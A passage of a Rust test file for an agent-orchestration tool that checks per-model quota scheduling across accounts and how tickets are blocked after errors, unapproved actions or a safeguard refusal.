    let argv = h.launches(&h.worktree_of(&t.id)).pop().unwrap();
    let after = |flag: &str| argv[argv.iter().position(|x| x == flag).unwrap() + 1].clone();
    assert_eq!(
        (after("--model"), after("--effort")),
        ("opus".to_string(), "max".to_string())
    );
}

// ---------- A model's own quota (ESC-312) ----------

/// The real answer of Claude Code 2.1.314 with Fable's week at 97 % (`fable-over`), its resets in a
/// day from now: the fixture's dates would be past one day.
fn fable_over_now() -> Value {
    let path = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../tests/fixtures/claude-usage/fable-over.json");
    let mut v: Value = serde_json::from_str(&std::fs::read_to_string(path).unwrap()).unwrap();
    let day = chrono::DateTime::from_timestamp_millis(now_ms() + 24 * 3_600_000)
        .unwrap()
        .to_rfc3339();
    for row in v["limits"].as_array_mut().unwrap() {
        row["resets_at"] = day.clone().into();
    }
    v
}

/// A ticket of `model`.
fn draft_of(title: &str, model: &str) -> TicketDraft {
    TicketDraft {
        model: Some(model.into()),
        ..draft(title, &[], 5)
    }
}

/// Pro the only active account, its `claude` telling `usage` as its quota (`fake-usage.json`), read
/// so before any ticket starts.
async fn pro_alone_telling(h: &Harness, usage: &Value) -> Account {
    let pro = second_account(h);
    h.core
        .reorder_claude_accounts(&["pro".to_string(), "principal".to_string()])
        .unwrap();
    std::fs::create_dir_all(&pro.config_dir).unwrap();
    std::fs::write(
        Path::new(&pro.config_dir).join("fake-usage.json"),
        usage.to_string(),
    )
    .unwrap();
    h.set_settings(|s| {
        s.quota_pause = 95;
        for a in &mut s.accounts {
            a.active = a.id == "pro";
        }
    });
    h.record_usage("pro", crate::usage::reading_of(usage)).await;
    pro
}

#[tokio::test]
async fn fable_past_the_threshold_holds_the_fable_ticket_back_and_the_opus_one_starts() {
    let h = harness("tk312-fable-opus");
    let (p, _) = h.project(false).await;
    pro_alone_telling(&h, &fable_over_now()).await;
    h.set_board(&p.id, |s| s.max_parallel = 2);
    let fable = h
        .core
        .ticket_create(&p.id, draft_of("Sur Fable [ok]", "fable"))
        .await
        .unwrap();
    let opus = h
        .core
        .ticket_create(&p.id, draft_of("Sur Opus [ok]", "opus"))
        .await
        .unwrap();
    // Opus goes on, on the account whose week of every model is at 47 %.
    h.wait_ticket(&opus.id, "to test", |t| t.column == Column::Review)
        .await;
    assert_eq!(h.agent_of(&opus.id).account, "pro");
    // Its agent read the account's quota again: Fable's week still there, still past the threshold.
    h.wait_board_idle().await;
    let meters = h.core.usage.lock().account("pro").unwrap().meters.clone();
    assert!(
        meters
            .iter()
            .any(|m| m.model.as_deref() == Some("Fable") && m.pct == 97.0),
        "{meters:?}"
    );
    assert_eq!(h.ticket(&fable.id).column, Column::Todo);
    // Not every ticket is held: no pause of the autopilot is shown.
    assert_eq!(h.core.autopilot_pause(), None);
    // By its id, the default model of the account, or « default » resolved: Fable all the same.
    let by_id = h
        .core
        .ticket_create(&p.id, draft_of("Sur Fable aussi [ok]", "claude-fable-5-1"))
        .await
        .unwrap();
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&by_id.id).column, Column::Todo);
    // Principal on again, without a Fable quota spent: the Fable tickets go there.
    h.set_settings(|s| {
        for a in &mut s.accounts {
            a.active = true;
        }
    });
    h.core.schedule();
    assert_eq!(account_of_ticket(&h, &fable.id).await, "principal");
}

#[tokio::test]
async fn a_limit_of_fables_week_pauses_no_account_and_waits_for_fables_tickets_alone() {
    let h = harness("tk312-fable-limit");
    let (p, _) = h.project(false).await;
    // Under every threshold: the limit comes from the turn alone.
    let mut usage = fable_over_now();
    for row in usage["limits"].as_array_mut().unwrap() {
        row["percent"] = 10.into();
    }
    pro_alone_telling(&h, &usage).await;
    h.set_settings(|s| s.switch_on_limit = false);
    let fable = h
        .core
        .ticket_create(&p.id, draft_of("Sur Fable [ok]", "fable"))
        .await
        .unwrap();
    let agent = {
        h.wait("the Fable ticket's agent", |h| {
            h.ticket(&fable.id).agent_id.is_some()
        })
        .await;
        h.ticket(&fable.id).agent_id.unwrap()
    };
    h.wait_ticket(&fable.id, "to test", |t| t.column == Column::Review)
        .await;
    // Claude Code tells its agent it met Fable's own week, as 2.1.314 types it.
    let resets = now_ms() / 1000 + 3600;
    let h2 = h.core.agent(&agent).unwrap();
    let mut fx = crate::agent::Effects::default();
    h2.lock().handle_frame(
        &json!({"type":"rate_limit_event","rate_limit_info":{"status":"rejected","resetsAt":resets,
                "rateLimitType":"seven_day_overage_included",
                "unifiedWindows":{"seven_day_overage_included":{"utilization":1.0,"resetsAt":resets}}}}),
        &mut fx,
    );
    let (pid, name) = {
        let rt = h2.lock();
        (rt.meta.project_id.clone(), rt.meta.name.clone())
    };
    h.core.apply(&agent, &pid, &name, fx, None);
    h.core.plan_resume(&agent, Some(resets * 1000));
    // Fable's week of Pro is told full, under its name.
    let meters = h.core.usage.lock().account("pro").unwrap().meters.clone();
    assert!(
        meters
            .iter()
            .any(|m| m.model.as_deref() == Some("Fable") && m.pct == 100.0),
        "{meters:?}"
    );
    // Its wait holds the Fable tickets alone: an Opus one starts, a Fable one waits.
    assert!(h.core.quota_paused().is_empty());
    let opus = h
        .core
        .ticket_create(&p.id, draft_of("Sur Opus [ok]", "opus"))
        .await
        .unwrap();
    let other = h
        .core
        .ticket_create(&p.id, draft_of("Sur Fable encore [ok]", "fable"))
        .await
        .unwrap();
    h.wait_ticket(&opus.id, "to test", |t| t.column == Column::Review)
        .await;
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&other.id).column, Column::Todo);
    assert_eq!(h.core.autopilot_pause(), None);
}

/// ESC-853: Claude Code flags an error on a turn whose text is the agent's final reply, with no cause beside it. The
/// ticket reads its report as that of any turn, and is not blocked with « Erreur : <its reply> ».
#[tokio::test]
async fn a_ticket_whose_reply_is_flagged_an_error_with_no_cause_reads_its_report() {
    let h = harness("tk-flagged");
    let (p, _) = h.project(false).await;
    let t = h
        .core
        .ticket_create(
            &p.id,
            draft("Finir [ok] [fin-en-erreur]", &["un", "deux"], 5),
        )
        .await
        .unwrap();
    h.wait_ticket(&t.id, "to test or blocked", |t| {
        t.column == Column::Review || t.blocked.is_some()
    })
    .await;
    let done = h.ticket(&t.id);
    assert_eq!(done.blocked, None);
    assert_eq!(done.column, Column::Review);
    assert!(done.criteria.iter().all(|c| c.ok), "{:?}", done.criteria);
}

/// ESC-853: the same reply, but actions auto mode could not check did not run: a real cause, which blocks the ticket
/// in its own words, never the agent's reply.
#[tokio::test]
async fn a_ticket_whose_actions_auto_mode_could_not_check_is_blocked_with_that_cause() {
    let h = harness("tk-unchecked");
    let (p, _) = h.project(false).await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Finir [ok] [fin-non-verifiee]", &["un"], 5))
        .await
        .unwrap();
    h.wait_ticket(&t.id, "blocked", |t| t.blocked.is_some())
        .await;
    let blocked = h.ticket(&t.id);
    assert_eq!(blocked.column, Column::Doing);
    assert_eq!(
        blocked.blocked.as_deref(),
        Some("Erreur : Le mode Auto n’a pas pu vérifier 1 action(s) de l’agent : elles n’ont pas tourné. Reprends-le, ou passe-le dans un autre mode.")
    );
}

/// ESC-898: those that needed an approval nobody could give block it too, auto mode not named.
#[tokio::test]
async fn a_ticket_whose_actions_nobody_could_approve_is_blocked_with_that_cause() {
    let h = harness("tk-nobody");
    let (p, _) = h.project(false).await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Finir [ok] [fin-sans-accord]", &["un"], 5))
        .await
        .unwrap();
    h.wait_ticket(&t.id, "blocked", |t| t.blocked.is_some())
        .await;
    let blocked = h.ticket(&t.id);
    assert_eq!(blocked.column, Column::Doing);
    assert_eq!(
        blocked.blocked.as_deref(),
        Some("Erreur : 1 action(s) de l’agent demandaient un accord que personne ne pouvait donner : elles n’ont pas tourné. Reprends-le, ou passe-le dans un autre mode.")
    );
}

#[tokio::test]
async fn a_ticket_whose_turn_a_safeguard_refused_is_blocked_for_it_and_is_not_sent_again_by_itself()
{
    let h = harness("tk-refusal");
    let (p, _) = h.project(false).await;
    let t = h
        .core
        .ticket_create(&p.id, draft("Lire la page [refus]", &[], 5))
        .await
        .unwrap();
    h.wait_ticket(&t.id, "blocked", |t| t.blocked.is_some())
        .await;
    let blocked = h.ticket(&t.id);
    assert_eq!(
        (blocked.column, blocked.blocked.as_deref()),
        (Column::Doing, Some("Refus d'un safeguard d'Anthropic"))
    );
    let aid = blocked.agent_id.unwrap();
    let cwd = std::path::PathBuf::from(h.agent(&aid).cwd);
    // Nothing takes it up by itself: it would be refused again as it is.
    h.core.schedule();
    tokio::time::sleep(std::time::Duration::from_millis(800)).await;
    assert_eq!(h.stdin_messages(&cwd).len(), 1);
    assert_eq!(
        h.ticket(&t.id).blocked.as_deref(),
        Some("Refus d'un safeguard d'Anthropic")
    );
    // « Reprendre »: its first turn was refused, nothing came before it, so its next start is a new conversation.
    let launched = h.launches(&cwd).len();
    h.core.ticket_resume(&t.id).await.unwrap();
    h.wait("started again", |h| h.launches(&cwd).len() > launched)
        .await;
    let argv = h.launches(&cwd).pop().unwrap();
    assert!(!argv.iter().any(|a| a.starts_with("--resume")), "{argv:?}");
}
